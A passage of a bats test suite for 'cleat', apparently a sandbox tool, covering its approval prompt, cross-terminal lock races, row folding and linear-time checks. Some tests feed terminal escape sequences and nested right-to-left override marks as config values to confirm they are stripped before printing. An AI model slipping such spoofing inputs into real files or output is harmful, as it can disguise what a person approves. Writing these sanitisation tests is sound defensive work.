@test "question: a yes the store cannot keep says so in one line" {
  local p="$TEST_TEMP/rostore"
  [ "$(id -u)" -ne 0 ] || skip "root writes anywhere"
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  printf '[caps]\ngit\ngh\n' > "$p/.cleat"
  chmod 0500 "$CLEAT_CONFIG_DIR/approved"
  _person
  run resolve_caps "$p" <<< "y"
  chmod 0700 "$CLEAT_CONFIG_DIR/approved"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  refute_output --partial "Applied"
  # The bracket, then the one error line (here behind it: an answer read
  # from a here-string is not echoed) and the blank line that ends the frame.
  run awk 'NF { last = $0 } END { print last }' <<< "$output"
  assert_output "    Apply the changes? [y/N]   ✖ Could not write the approval under $CLEAT_CONFIG_DIR"
  run _copy_of "$p"
  assert_output "$(printf '[caps]\ngit')"
}

# T11 of round T (side a F2): the memo holds one fingerprint a box. A no at
# the default box and a no at a named box with an env file of its own do not
# take each other's place, so neither is asked again at every start.
@test "question: a no is remembered for each box apart" {
  local p="$TEST_TEMP/membox" b out
  mkdir -p "$p"
  printf '[caps]\nenv\ngit\n' > "$p/.cleat"
  printf 'FOO\n' > "$p/.cleat.env"
  printf 'BAR\n' > "$p/.cleat.work.env"
  approve_cleat "$p"
  printf '[caps]\nenv\ngit\ndocker\n' > "$p/.cleat"
  _person
  for b in main work; do
    _BOX=$b
    _CFG_DONE=""
    run resolve_caps "$p" <<< "n"
    assert_output --partial "Apply the changes?"
  done
  for b in main work main work; do
    _BOX=$b
    _CFG_DONE=""
    run resolve_caps "$p" <<< "n"
    refute_output --partial "Apply the changes?"
    assert_output --partial ".cleat has changes you declined. Review them: cleat trust"
  done
  # The memo is two lines, each two md5s: no box name of its own text.
  _cfg_dir "$p"
  run awk 'END { print NR }' "$_CFG_D/declined"
  assert_output "2"
  run grep -cvE '^[0123456789abcdef]{32} [0123456789abcdef]{32}$' "$_CFG_D/declined"
  assert_output "0"
  # A yes of cleat trust clears the memo of every box, as before.
  _BOX=""
  run cmd_trust "$p" <<< "y"
  run test -e "$_CFG_D/declined"
  assert_failure
}

# T11: the memo is bounded and a box name of any text cannot break its lines.
# The one fingerprint an older store wrote is no line of a box: that box is
# asked once more, never less.
# A5 of round T (X9 of round T2): a decline staged the store before it took
# the store's lock, so an approval in another terminal between that copy and
# its commit was undone. The stand-in of the lock makes the other terminal's
# approval land right there: the decline fills its stage under the lock now.
@test "question: a no keeps an approval another terminal wrote while it waited for the lock" {
  local p="$TEST_TEMP/race" fp
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  eval "$(declare -f _open_lock_take | sed '1s/^_open_lock_take/_real_lock_take/')"
  _open_lock_take() {
    if [[ ! -e "$TEST_TEMP/other-terminal" ]]; then
      : > "$TEST_TEMP/other-terminal"
      printf '[caps]\nssh\n' > "$p/.cleat"
      approve_cleat "$p"
    fi
    _real_lock_take "$@"
  }
  fp="$(printf '%032d' 7)"
  _cfg_decline "$p" main "$fp"
  run test -e "$TEST_TEMP/other-terminal"
  assert_success
  run _copy_of "$p"
  assert_output "$(printf '[caps]\nssh')"
  run _cfg_declined_is "$p" main "$fp"
  assert_success
}

# W5 of round H (A6 of round T2's check): an approval staged the store
# before it took the lock, so a cleat untrust in another terminal while the
# question waited was undone in part: the yes put back the setup hashes and
# the host variable names of another env file. It stages empty now and
# takes the rest under the lock. The stand-in of the lock makes the other
# terminal's untrust land right there.
@test "question: a yes keeps an untrust another terminal made while it waited for the lock" {
  local p="$TEST_TEMP/raceyes"
  mkdir -p "$p"
  printf '[caps]\nenv\n' > "$CLEAT_GLOBAL_CONFIG"
  printf '[caps]\ngit\n[box.ci.setup]\necho ci\n' > "$p/.cleat"
  printf 'CI_NAME\n' > "$p/.cleat.ci.env"
  approve_cleat "$p" ci
  _cfg_dir "$p"
  run cat "$_CFG_D/env"
  assert_output --partial "CI_NAME"
  run test -s "$_CFG_D/setup"
  assert_success
  # A yes over the copy writes its own copy, not the store's.
  printf '[caps]\ngh\n[box.ci.setup]\necho ci\n' > "$p/.cleat"
  approve_cleat "$p" ci
  run _copy_of "$p"
  assert_output "$(printf '[caps]\ngh\n[box.ci.setup]\necho ci')"
  printf '[caps]\nssh\n' > "$p/.cleat"
  rm -f "$p/.cleat.ci.env"
  eval "$(declare -f _open_lock_take | sed '1s/^_open_lock_take/_real_lock_take/')"
  _open_lock_take() {
    if [[ ! -e "$TEST_TEMP/other-terminal" ]]; then
      : > "$TEST_TEMP/other-terminal"
      ( cmd_untrust "$p" ) > /dev/null 2>&1
    fi
    _real_lock_take "$@"
  }
  _cfg_snapshot "$p"
  _cfg_payloads "$_CFG_SNAP" "$p"
  _cfg_approve "$p" PS .cleat.env ""
  _cfg_snap_drop
  run test -e "$TEST_TEMP/other-terminal"
  assert_success
  run _copy_of "$p"
  assert_output "$(printf '[caps]\nssh')"
  _cfg_dir "$p"
  run cat "$_CFG_D/env"
  refute_output --partial "CI_NAME"
  run cat "$_CFG_D/setup"
  assert_output ""
}

@test "question: the memo of declined proposals is bounded and keeps its lines" {
  local p="$TEST_TEMP/membound" i
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  _cfg_dir "$p"
  printf 'f0f0f0f0f0f0f0f0f0f0f0f0f0f0f0f0\n' > "$_CFG_D/declined"
  run _cfg_declined_is "$p" main "f0f0f0f0f0f0f0f0f0f0f0f0f0f0f0f0"
  assert_failure
  _cfg_decline "$p" $'a box\nwith a line' "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
  run _cfg_declined_is "$p" $'a box\nwith a line' "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
  assert_success
  run _cfg_declined_is "$p" "a box" "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
  assert_failure
  for i in $(seq 1 40); do
    _cfg_decline "$p" "box$i" "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"
  done
  run awk 'END { print NR }' "$_CFG_D/declined"
  assert_output "$_CFG_DECLINED_MAX"
  run _cfg_declined_is "$p" box40 "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"
  assert_success
  run _cfg_declined_is "$p" box1 "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"
  assert_failure
  run grep -cvE '^[0123456789abcdef]{32} [0123456789abcdef]{32}$' "$_CFG_D/declined"
  assert_output "0"
}

# T16 of round T (R7 of the check of round Q): the help line of --show says
# what it prints since round Q, inside 78 columns.
@test "cmd_trust --help: --show prints it all in full and asks nothing, inside 78 columns" {
  local line
  run cmd_trust --help
  assert_success
  assert_line "       cleat trust --show [path]    Print it all in full and ask nothing"
  while IFS= read -r line; do
    [[ ${#line} -le 78 ]] || fail "a help line passes 78 columns: $line"
  done <<< "$output"
}

@test "question: the rows are folded for a person at a window of 80 columns, never cut" {
  local f long
  long="$(printf 'dir%.0s' $(seq 1 13))"
  f="$(_prop_file "[caps]\ngit\nssh\nenv\ngh\n[fork]\nexclude = $long/a\nexclude = $long/b\n[box.dev.caps]\ndocker\n")"
  _is_tty() { return 0; }
  _term_size() { printf '40 80'; }
  run _ask "$f" first <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  # The headline goes on under its own words.
  assert_line --index 0 "  ▸ This project's .cleat asks for more than a plain box, its boxes also get"
  assert_line --index 1 "    docker"
  assert_line --index 2 "    Host access     env, gh, git, ssh"
  assert_output --partial "$long/a,"
  assert_output --partial "$long/b"
  # The folded value goes on under itself, at column 20.
  assert_line --regexp "^                    $long/b$"
  local line
  while IFS= read -r line; do
    [[ ${#line} -le 80 ]] || fail "a row passes 80 columns: $line"
  done <<< "$output"
}

@test "question: what does not fit the window is not asked, cleat trust is named (J3)" {
  local f
  f="$(_prop_file '[caps]\ngit\n[resources]\nmemory = 8g\n[box.a.caps]\nssh\n[box.b.caps]\nssh\n[box.c.caps]\nssh\n')"
  _is_tty() { return 0; }
  _term_size() { printf '8 80'; }
  run _ask "$f" first <<< "y"
  assert_equal "$status" 2
  assert_output --partial ".cleat asks for more than fits here. Review it: cleat trust"
  refute_output --partial "Apply it"
  # cleat trust shows it all and asks.
  run _cfg_ask "$TEST_TEMP/askp" trust first "$f" /dev/null/x "" "" "" <<< "y"
  assert_success
  assert_output --partial "Apply it"
}

# Q5 of round Q: every value of the file is made safe before it is printed.
# An escape, a control byte and a direction mark of a fork exclude and of a
# setup command reach no terminal and move no row.
@test "question: escapes, controls and direction marks of the file reach no terminal" {
  local f esc rlo cr
  esc=$'\033'
  rlo=$'\342\200\256'
  cr=$'\r'
  f="$(_prop_file "[fork]\nexclude = a${esc}[2Jb\nexclude = c${rlo}d\n[setup]\necho x${rlo}y${cr}z\necho ${esc}]0;title${esc}\\\\\\\\\n")"
  run _ask "$f" first <<< "n"
  assert_failure
  refute_output --partial "${esc}[2J"
  refute_output --partial "${esc}]0"
  refute_output --partial "$rlo"
  refute_output --partial "$cr"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "    Fork excludes   a[2Jb, c?d"
  assert_line "                    echo x?yz"
}

# U4 of round T2 (S1 of the last check of round T): a direction mark becomes
# '?', never nothing, so the bytes around a mark nested in another cannot
# join into a new one. Each kind inside each kind, at a launch and in
# cleat trust --show.
_nested_marks() {
  printf 'echo a\342\342\200\256\200\256b \342\342\201\246\201\246c'
  printf ' \342\342\200\256\201\251d \342\342\201\246\200\256e\n'
}

_no_mark_in() {                          # <text>
  local m
  for m in '\342\200\216' '\342\200\217' '\342\200\252' '\342\200\253' '\342\200\254' \
           '\342\200\255' '\342\200\256' '\342\201\246' '\342\201\247' '\342\201\250' '\342\201\251'; do
    case "$1" in *"$(printf "$m")"*) printf 'mark %s\n' "$m"; return 1 ;; esac
  done
  printf 'none\n'
}

@test "question: a direction mark nested in another reaches no frame and no cleat trust --show" {
  local p="$TEST_TEMP/nested"
  ui_utf8
  mkdir -p "$p"
  { printf '[setup]\n'; _nested_marks; } > "$p/.cleat"
  _person
  _term_size() { printf '30 80'; }
  run resolve_caps "$p" <<< "n"
  # The bytes left around the inner '?' are no whole character: '?' each.
  assert_output --partial "echo a????b ????c ????d ????e"
  run _no_mark_in "$output"
  assert_output "none"
  run cmd_trust --show "$p"
  assert_output --partial "Waiting in .cleat, not applied"
  run _no_mark_in "$output"
  assert_output "none"
}

# Side b F1 of the check of round Q: a tab or a wide character of the file
# moves no row. Every row of the frame stands at column 5 or right of it
# (the headline at 3), holds no tab and is narrower than the window.
_frame_rows_bad() {                      # <frame text> <cols>
  local l bad=""
  while IFS= read -r l; do
    [[ -n "$l" ]] || continue
    case "$l" in *$'\t'*) bad+="tab: $l"$'\n' ;; esac
    case "$l" in "    "*|"  ▸ This project"*) ;; *) bad+="left: $l"$'\n' ;; esac
    _ui_width "$l"
    [[ $_UI_T -lt $2 ]] || bad+="wide: $l"$'\n'
  done <<< "$1"
  printf '%s' "$bad"
}

@test "question: a tab or a wide character of the file moves no row of the frame" {
  local f tabs wide
  # A person's terminal is UTF-8: there bash counts a wide glyph as one
  # character, not as its three bytes.
  ui_utf8
  tabs=$'\t\t\t\t\t\t\t\t\t'
  wide="$(printf '\344\270\255%.0s' $(seq 1 50))"
  f="$(_prop_file "[fork]\nexclude = a${tabs}Y  ▸ Not applied. The box starts without it.\n[setup]\necho a${tabs}X  ▸ Applied. Undo with: cleat untrust\necho ${wide}\n")"
  _is_tty() { return 0; }
  _term_size() { printf '40 80'; }
  run _cfg_ask "$TEST_TEMP/askp" trust first "$f" /dev/null/x <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  run _frame_rows_bad "$output" 80
  assert_output ""
}

@test "question: a tab in the path of a setup script whose bytes changed reaches no terminal" {
  local p="$TEST_TEMP/sctab"
  mkdir -p "$p"
  printf 'echo one\n' > "$p/a"$'\t'"b.sh"
  printf '[setup]\nscript ./a\tb.sh\n' > "$p/.cleat"
  approve_cleat "$p"
  printf 'echo two\n' > "$p/a"$'\t'"b.sh"
  _person
  run cmd_trust "$p" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line --regexp "^    Setup script    \./a b\.sh changed$"
  refute_output --partial $'\t'
}

@test "question: the rows of a launch are counted by the columns they take" {
  local text="" i wide
  # A person's terminal is UTF-8: there bash counts a wide glyph as one
  # character, not as its three bytes.
  ui_utf8
  wide="$(printf '\344\270\255%.0s' $(seq 1 50))"
  for i in $(seq 1 15); do text+="    $wide"$'\n'; done
  _term_size() { printf '30 80'; }
  # Fifteen lines of 104 columns take 30 rows: with the question they do
  # not fit 30.
  run _cfg_fits "${text%$'\n'}"
  assert_failure
  run _cfg_fits "    a"
  assert_success
}

# ── A host compared with itself ─────────────────────────────────────────────
# The helpers that judge "this does not grow faster than its input" by the
# host it runs on (_lin_within, _lin_ref_within) are in
# test/lib/lin_common.bash.

# T1 of round T: a setup line the box wrote holds no start. The fold of one
# line is one walk, so its cost grows with the line and not with its square.
# The frame is built in a child with the debug trap of bats off (it costs
# each command of the walk fifty times over), bounded by the test's own
# poll: the mutant is slow, not wrong. Nothing is cut: the rows put together
# are the line (J3).
_fold_timed() {                          # <file of the line> <out>
  local line
  trap - DEBUG
  set +T
  line="$(cat "$1")"
  _is_tty() { return 0; }
  _term_size() { printf '30 80'; }
  _CFG_FRAME_COLS=80
  _CFG_FRAME_MAXROWS=0
  _CFG_ROWS=""
  _cfg_cmd_rows "$line"
  printf '%s' "$_CFG_ROWS" > "$2.tmp"
  mv "$2.tmp" "$2"
}

# The whole frame of cleat trust --show for a canonical file whose setup
# line is in <file of the line>: what reads the file for the frame and puts
# the frame together is linear too.
_frame_timed() {                         # <file of the line> <out>
  local f="$1.canon"
  trap - DEBUG
  set +T
  { printf '[setup]\n'; cat "$1"; printf '\n'; } > "$f"
  _is_tty() { return 0; }
  _term_size() { printf '30 80'; }
  _CFG_PL_SEC=()
  _CFG_PL=()
  _cfg_ask "$TEST_TEMP/askp" show first "$f" /dev/null/x "" "" "" > "$2.tmp" || true
  mv "$2.tmp" "$2"
}

_fold_one() { _fold_timed "$1" "$1.rows"; }
_frame_one() { _frame_timed "$1" "$1.frame"; }
_boxes_one() { _cfg_boxes_of "$1" > "$1.boxes"; }

# The fold of the line in <larger> against the fold of <smaller>, a tenth of
# it, judged by _lin_within. With frame the whole frame of each, with an
# allowance of 40: bash 3.2.57 builds the frame of ten times the line in
# about 13 times the time, a little over linear. The reader that a mutant
# makes square is timed alone before it.
_fold_within() {                         # <larger> <smaller> [frame]
  local out="$1.rows" run=_fold_one _LIN_RATIO="$_LIN_RATIO"
  if [[ "${3:-}" == frame ]]; then
    out="$1.frame"
    run=_frame_one
    _LIN_RATIO=40
  fi
  _lin_within "$run" "$1" "$2" || return 1
  # The rows put together, each without its column and its bold, are the
  # line: a row that ended at a space lost only that space.
  sed $'s/\033\\[[0-9;]*m//g; s/^                    //' "$out" > "$out.plain"
  printf 'folded\n'
}

@test "question: a long setup line is folded in one walk and nothing of it is cut" {
  local d="$TEST_TEMP/longline" w
  ui_utf8
  mkdir -p "$d"
  head -c 200000 /dev/zero | tr '\0' 'a' > "$d/ascii"
  head -c 20000 /dev/zero | tr '\0' 'a' > "$d/ascii-s"
  w="$(printf '\344\270\255%.0s' $(seq 1 32000))"
  printf 'echo %s' "$w" > "$d/wide"
  printf 'echo %s' "$(printf '\344\270\255%.0s' $(seq 1 3200))" > "$d/wide-s"
  run _fold_within "$d/ascii" "$d/ascii-s"
  assert_output "folded"
  run awk '{ n += length($0) } END { print NR, n }' "$d/ascii.rows.plain"
  assert_output "3390 200000"
  run _fold_within "$d/wide" "$d/wide-s"
  assert_output "folded"
  # "echo" alone, then 32000 wide characters of two columns, 29 a row of 59.
  run awk 'END { print NR }' "$d/wide.rows.plain"
  assert_output "1105"
  # 8,000 tabs (fix 1, F8): each is a space, by tr. A substitution of the
  # shell costs bash 3.2 the cube of the tabs, most of a minute here.
  { printf 'echo '; printf 'a\t%.0s' $(seq 1 8000); } > "$d/tabs"
  { printf 'echo '; printf 'a\t%.0s' $(seq 1 800); } > "$d/tabs-s"
  run _fold_within "$d/tabs" "$d/tabs-s"
  assert_output "folded"
  run grep -c $'\t' "$d/tabs.rows.plain"
  assert_output "0"
  run tr -cd 'a' < "$d/tabs.rows.plain"
  assert_output "$(printf 'a%.0s' $(seq 1 8000))"
  # The whole frame of a longer line: a strip by a pattern that finds
  # nothing would cost most of a minute here, its square, against a few
  # seconds.
  mkdir -p "$TEST_TEMP/askp"
  head -c 900000 /dev/zero | tr '\0' 'a' > "$d/long"
  head -c 90000 /dev/zero | tr '\0' 'a' > "$d/long-s"
  # What reads the file for the frame, alone, first: the whole frame is
  # mostly the fold of its rows, so a reader that costs the square of the
  # line stands out most here.
  { printf '[setup]\n'; cat "$d/long"; printf '\n'; } > "$d/long.rd"
  { printf '[setup]\n'; cat "$d/long-s"; printf '\n'; } > "$d/long-s.rd"
  run _lin_within _boxes_one "$d/long.rd" "$d/long-s.rd"
  assert_success
  run _fold_within "$d/long" "$d/long-s" frame
  assert_output "folded"
  # A blank line, the headline, the setup row, 15255 rows of the line and
  # the consequence.
  run awk 'END { print NR }' "$d/long.frame"
  assert_output "15259"
  run sed -n 1p "$d/wide.rows.plain"
  assert_output "echo"
  run tr -d '\n' < <(sed 1d "$d/wide.rows.plain")
  assert_output "$w"
}

# T2 of round T (R1 of the check of round Q): no row of a folded command
# reaches the last column of the window and no empty row follows it. Every
# width from 20 to 80 columns. Below 23 columns the indent of 20 and one
# character of the command (two columns for a wide one) fill the window:
# there only nothing is lost and no row is empty (a launch does not ask
# there). No row begins with a combining mark split from its base (F2), a
# mark after a space included, nor with a space (W8 of round H).
_fold_sweep() {
  local wide=$'\344\270\255' cmds=() c cols row rows joined bad="" room
  trap - DEBUG
  set +T
  for cols in $(seq 20 80); do
    room=$(( cols - 21 ))
    [[ $room -ge 1 ]] || room=1
    cmds=("$(printf 'a%.0s' $(seq 1 $(( room + 1 ))))"
          "echo $(printf 'b%.0s' $(seq 1 $(( room - 4 ))))"
          "$(printf '%s%.0s' "$wide" $(seq 1 $(( room / 2 + 1 ))))"
          "echo $(printf "${wide}b %.0s" $(seq 1 30))"
          "a b c d e f g h i j k l m n o p q r s t u v w x y z a b c d e f g h"
          "$(printf 'e\314\201%.0s' $(seq 1 $(( room + 3 ))))"
          "echo $(printf 'xe\314\201\314\202%.0s' $(seq 1 $(( room / 2 + 2 ))))"
          "$(printf 'w %.0s' $(seq 1 40))"$'\314\201x'
          "$(printf 'w %.0s' $(seq 1 40))"$'\314\201\314\202x w w w w w w w w w w w w w w w w w w w w w w'
          "$(printf "ab ${wide}e\314\201 %.0s" $(seq 1 20))"
          "$(printf 'a%.0s' $(seq 1 $room)) $(printf 'b%.0s' $(seq 1 $room)) c")
    for c in "${cmds[@]}"; do
      _CFG_ROWS=""
      _CFG_FRAME_COLS="$cols"
      _CFG_FRAME_MAXROWS=0
      _cfg_cmd_rows "$c"
      rows="$(printf '%s' "$_CFG_ROWS" | sed $'s/\033\\[[0-9;]*m//g')"
      joined=""
      while IFS= read -r row; do
        [[ -n "${row:20}" ]] || bad+="empty row at $cols: [$c]"$'\n'
        # A fold drops the one space it breaks at (W8 of round H).
        [[ "${row:20:1}" != " " || $cols -lt 23 ]] || bad+="a row begins with a space at $cols: [$row]"$'\n'
        ! _cfg_mark_first "${row:20}" || bad+="a mark split from its base at $cols: [$row]"$'\n'
        # A combining mark draws no column: measured without the marks.
        _ui_width "$(printf '%s' "$row" | LC_ALL=C sed $'s/\314[\200-\277]//g;s/\315[\200-\257]//g')"
        [[ $_UI_T -lt $cols || $cols -lt 23 ]] || bad+="last column at $cols: [$row]"$'\n'
        joined+="${row:20}"
      done <<< "$rows"
      [[ "${c// /}" == "${joined// /}" ]] || bad+="lost at $cols: [$c]"$'\n'
    done
  done
  printf '%s' "$bad"
}

# W8 of round H (B7 of round T2's first check): a value of one word wider
# than the room after the label (a long exclude, a list with no spaces) is
# folded inside the word, as a command is. The kit's fold breaks at spaces
# alone: at 60x200 a launch asked with a row of 2058 columns.
@test "question: a value of one long word folds inside the word" {
  local v row n=0 w
  ui_utf8
  _is_tty() { return 0; }
  _term_size() { printf '60 200'; }
  for w in 80 200; do
    for v in "$(printf 'a%.0s' $(seq 1 2049))" "$(printf '\344\270\255%.0s' $(seq 1 700))" "x $(printf 'b%.0s' $(seq 1 300)) y"; do
      _CFG_ROWS=""
      _CFG_FRAME_COLS="$w"
      _CFG_FRAME_MAXROWS=0
      _CFG_FRAME_N=0
      _cfg_row "Fork excludes" "$v"
      run sed $'s/\033\\[[0-9;]*m//g' <<< "${_CFG_ROWS%$'\n'}"
      assert_line --index 0 --regexp '^    Fork excludes   [^ ]'
      while IFS= read -r row; do
        _ui_width "$row"
        run test "$_UI_T" -lt "$w"
        assert_success
        n=$(( n + 1 ))
      done <<< "$(sed $'s/\033\\[[0-9;]*m//g' <<< "${_CFG_ROWS%$'\n'}")"
      run printf '%s' "$_CFG_FRAME_N"
      assert_output "$(printf '%s' "$_CFG_ROWS" | awk 'END { print NR }')"
    done
  done
  # A value that fits keeps the kit's fold: one row.
  _CFG_ROWS=""
  _CFG_FRAME_COLS=80
  _cfg_row "Fork excludes" "dist, build"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "${_CFG_ROWS%$'\n'}"
  assert_output "    Fork excludes   dist, build"
}

# W8 of round H (B5 of round T2's first check): the warning that a box's
# host variables were not passed folds as the kit folds, in a window of 80
# too, where its first row reached the last column.
@test "question: the warning of host variables not passed folds inside the window" {
  local p="$TEST_TEMP/envfold" row
  mkdir -p "$p"
  printf '[caps]\nenv\n' > "$CLEAT_GLOBAL_CONFIG"
  printf 'AWS_PROFILE\n' > "$p/.cleat.env"
  _is_tty() { return 0; }
  _term_size() { printf '10 80'; }
  _project_env_view "$p/.cleat.env" main
  run _warn_project_env_view "$p/.cleat.env" main
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line --index 0 --partial "  ! Not passing the host variables .cleat.env asks for: AWS_PROFILE"
  while IFS= read -r row; do
    run test "${#row}" -lt 80
    assert_success
  done <<< "$output"
}

@test "question: no row of a folded command reaches the last column or is empty" {
  local i
  ui_utf8
  # A command exactly one column wider than the room at 80 columns: one row
  # of the room's 59 columns, then one of a single character.
  _CFG_ROWS=""
  _CFG_FRAME_COLS=80
  _CFG_FRAME_MAXROWS=0
  _cfg_cmd_rows "$(printf 'a%.0s' $(seq 1 60))"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "${_CFG_ROWS%$'\n'}"
  assert_line --index 0 "                    $(printf 'a%.0s' $(seq 1 59))"
  assert_line --index 1 "                    a"
  run _fold_sweep
  assert_output ""
}

# F6 of round T (X10 of round T2): below 23 columns a folded row of a
# command reaches the last column, so a launch there does not ask. It
# prints the one line naming cleat trust. From 23 columns it asks.
@test "question: a launch in a window narrower than 23 columns does not ask" {
  local f
  ui_utf8
  f="$(_prop_file '[setup]\necho hello\n')"
  _is_tty() { return 0; }
  _term_size() { printf '60 22'; }
  run _ask "$f" first <<< "y"
  assert_equal "$status" 2
  refute_output --partial "Apply it"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "Review it:"
  _term_size() { printf '60 23'; }
  run _ask "$f" first <<< "y"
  assert_success
  assert_output --partial "Apply it"
}

# T1 of round T: a launch builds no more rows than its window shows. A
# frame taller than that is not asked, so the rest is never folded.
# Fix 1 of round T (F5 of its check): the rows that bound a launch are
# counted one read a row. A substitution by a bracket pattern cost bash 3.2
# the cube of the text and bash 5 its square. Counted in a child with the
# debug trap of bats off, bounded by the test's own poll: the mutant is slow,
# not wrong.
_count_one() {
  _CFG_FRAME_N=0
  _CFG_FRAME_MAXROWS=0
  _cfg_rows_count "$(cat "$1")"
  printf '%s' "$_CFG_FRAME_N" > "$1.n"
}

# The count of the rows of <larger> against <smaller>, a tenth of it,
# judged by _lin_within. Prints the count of the larger.
_count_within() {                        # <larger> <smaller>
  _lin_within _count_one "$1" "$2" || return 1
  cat "$1.n"
}

@test "question: the rows of a launch are counted in one walk" {
  local d="$TEST_TEMP/count" text="" i wide
  ui_utf8
  mkdir -p "$d"
  head -c 20000 /dev/zero | tr '\0' 'a' > "$d/row"
  head -c 2000 /dev/zero | tr '\0' 'a' > "$d/row-s"
  run _count_within "$d/row" "$d/row-s"
  assert_output "1"
  head -c 300000 /dev/zero | tr '\0' 'a' | fold -w 59 > "$d/rows"
  head -c 30000 /dev/zero | tr '\0' 'a' | fold -w 59 > "$d/rows-s"
  run _count_within "$d/rows" "$d/rows-s"
  assert_output "5085"
  # A line longer than 256 characters is measured in blocks: 300 wide
  # characters take 604 columns, 8 rows at 80, so it and 23 short lines
  # do not fit 30 rows with the question. Counted by its characters they
  # would.
  wide="$(printf '\344\270\255%.0s' $(seq 1 300))"
  text="    $wide"
  for i in $(seq 1 23); do text+=$'\n'"    a"; done
  _term_size() { printf '30 80'; }
  run _cfg_fits "$text"
  assert_failure
  text="    $(printf 'a%.0s' $(seq 1 300))"
  for i in $(seq 1 23); do text+=$'\n'"    a"; done
  run _cfg_fits "$text"
  assert_success
  # A line of more characters than the window holds is over at once.
  run _cfg_fits "$(printf 'a%.0s' $(seq 1 2401))"
  assert_failure
}

# Fix 1 of round T (F9 of its check): a list is joined once and made safe in
# one call, never a subshell a line (10,000 lines took most of a minute), and
# a launch stops building it once it is longer than the window holds. Built
# in a child with the debug trap of bats off, bounded by the test's own poll.
_list_one() {                            # <file of the lines> <rows>
  _CFG_FRAME_MAXROWS="$2"
  _CFG_FRAME_COLS=80
  _cfg_list "$(cat "$1")" > "$1.list"
}

# The list of <file> made safe for a launch of <rows> rows (0 for cleat
# trust), judged by _lin_ref_within: at most 60 times the floor of this
# host. The fault this is for is a cost a line, a subshell for each, which
# is no growth: it is linear and a hundred times slower. A launch of 30
# rows stops building the list early and may take 3 times the floor (round
# M4 of v1.7.0): the right code read 0.2 to 0.5 on every leg of the fourth
# CI run, the mutant that builds the whole list 14.0 on an x86 runner. 3
# is near the root of their product, so each side has room of four or more.
_list_within() {                         # <file> <rows>
  local m=60
  [[ "$2" == 0 ]] || m=3
  _lin_ref_within _list_one "$1" "$m" "$2" || return 1
  printf 'built\n'
}

@test "question: a long list is made safe in one call and a launch stops building it" {
  local d="$TEST_TEMP/list" full l f
  _door_lift
  ui_utf8
  mkdir -p "$d"
  { seq 1 9999 | sed 's/^/dir/'; printf 'a\tb\033[31m\n'; } > "$d/lines"
  full="$(seq 1 9999 | sed 's/^/dir/' | paste -sd, - | sed 's/,/, /g'), a b[31m"
  # cleat trust: the whole list, every line made safe (the tab a space, the
  # escape gone).
  run _list_within "$d/lines" 0
  assert_output "built"
  run cat "$d/lines.list"
  assert_output "$full"
  # A launch at 30 rows of 80 stops past 2,400 characters, the list it
  # built the start of the whole one.
  run _list_within "$d/lines" 30
  assert_output "built"
  l="$(cat "$d/lines.list")"
  run test "${#l}" -gt 2400
  assert_success
  run test "${#l}" -lt 5000
  assert_success
  run test "${full:0:${#l}}" = "$l"
  assert_success
  # The frame of that launch is over and asks nothing.
  _is_tty() { return 0; }
  _term_size() { printf '30 80'; }
  f="$(_prop_file "[fork]\n$(seq 1 3000 | sed 's/^/exclude = dir/' | tr '\n' '|' | sed 's/|/\\n/g')")"
  _cfg_frame_rows "$TEST_TEMP/askp" "$f" /dev/null/x first "" "" "" "$_CFG_FRAME_LIMIT"
  run printf '%s\n' "$_CFG_FRAME_OVER"
  assert_output "1"
}

# Fix 1 of round T (F1 of its check): a whole launch of a .cleat with one
# setup line of 250,000 characters (the read bound is 256 KB), a person at
# 30x80. The readers of the
# file strip a CR or a BOM only from a line that has one: a strip by a
# pattern that finds nothing costs bash the square of the line. A launch
# took over three minutes. In a child with the debug trap of bats off,
# bounded by the test's own poll: the mutant is slow, not wrong.
_launch_one() {                          # <project> [show]
  _person
  _term_size() { printf '30 80'; }
  if [[ "${2:-}" == show ]]; then
    cmd_trust --show "$1" < /dev/null > "$1.out" 2>&1 || true
  else
    resolve_caps "$1" <<< "n" > "$1.out" 2>&1 || true
  fi
}

# A launch of <larger> against one of <smaller>, whose line is a hundredth
# as long, judged by _lin_within with an allowance of 25. The numbers of
# the long line on three CI runners (smaller ms, larger ms, ratio), right
# code: x86 Linux bash 5.2 588, 2993, 5.0. arm64 Linux bash 5.2 590, 2268,
# 3.8. macOS bash 3.2 611, 6881, 11.2. The mutant of the strip that finds
# nothing: x86 576, 31936, 55.4. arm64 and macOS killed past 120 times.
# An allowance of 60 let the x86 mutant through. 25 is near the root of
# the product of 11.2 and 55.4: twice the room of the right code on the
# slowest host measured, the fast mutant twice over it. With show cleat
# trust --show of each, which folds every row of the line, so it has no
# fixed cost to speak of: there <smaller> is a tenth as long and the
# allowance 40, as for the whole frame.
_launch_within() {                       # <larger> <smaller> [show]
  local _LIN_RATIO=25
  [[ "${3:-}" != show ]] || _LIN_RATIO=40
  _lin_within _launch_one "$1" "$2" "${3:-}" || return 1
  printf 'started\n'
}

# <project> with a .cleat of [setup] and one line: <head>, then <count>
# bytes of the byte <unit> (as tr takes it), then <tail>.
_long_line_project() {                   # <project> <head> <unit> <count> <tail>
  mkdir -p "$1"
  { printf '[setup]\n%s' "$2"; head -c "$4" /dev/zero | tr '\0' "$3"; printf '%s\n' "$5"; } > "$1/.cleat"
}

# The reader of .cleat alone, a line of 250,000 characters against one a
# hundredth as long (round M4 of v1.7.0). The fourth CI run timed the
# mutant of the strip at 43.9 times on an x86 runner against the launch's
